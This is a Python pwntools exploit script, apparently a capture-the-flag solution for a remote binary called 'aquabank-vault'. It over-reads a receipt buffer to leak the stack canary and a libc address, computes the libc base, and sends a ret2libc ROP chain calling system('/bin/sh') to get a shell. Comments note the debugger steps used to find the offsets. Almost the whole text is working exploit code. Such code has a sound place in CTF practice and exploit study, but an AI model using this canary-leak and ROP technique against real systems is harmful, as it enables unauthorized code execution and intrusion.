#!/usr/bin/env python3
from pwn import *

context.binary = elf = ELF("./aquabank-vault", checksec=False)
libc = ELF("./libc.so.6", checksec=False)

#p = process(elf.path)
p = remote("offsec.m0lecon.it", 13523)

#since we have canary we have to get the offset for it as we can leak it as well 
#disass print_function buffer = rbp - 0x50,canary = rbp - 0x8  equal 0x48 = 72 then make a break point at the fwrite , run and enter the 64 *A to leak the canary and then the value  at rbp-0x8 is the canary
#inside pwndbg made a breakpoint fwrite and then the overflow then check all the 256 bytes with x/32gx $rbp-0x50 and with using vmmap the libc 0x7ffff7c00000
#made the subtraction 0x7ffff7c2a1ca-0x7ffff7c00000 = 0x2a1ca 

offset_canary = 136
canary_leak_offset = 72
offset_leak_libc = 0x2a1ca

p.sendlineafter(b"> ", b"1")
p.sendafter(b"Type the receipt header (up to 64 chars):\n", b"A" * 64)
p.recvuntil(b"--- RECEIPT ---\n")
leak = p.recvn(256)

for i in range(0, 256, 8):
    value = u64(leak[i:i+8])
    print(f"{i:03}: {hex(value)}")

canary = u64(leak[canary_leak_offset:canary_leak_offset + 8])
print(f"Leaked canary: {hex(canary)}")

libc_ret = u64(leak[152:160])
print(f"Leaked libc return address: {hex(libc_ret)}")

libc.address = libc_ret - offset_leak_libc
print(f"Libc base address: {hex(libc.address)}")

rop = ROP(libc)
pop_rdi = rop.find_gadget(["pop rdi", "ret"])[0]
ret = rop.find_gadget(["ret"])[0]

bin_sh = next(libc.search(b"/bin/sh\x00"))
system = libc.sym["system"]

payload = flat(
    b"A" * offset_canary,
    p64(canary),
    b"B" * 8, #for rbp
    p64(ret),
    p64(pop_rdi),
    p64(bin_sh),
    p64(system)
)

p.sendlineafter(b"> ", b"2")
p.sendafter(b"Enter your combination:\n", payload)

p.interactive()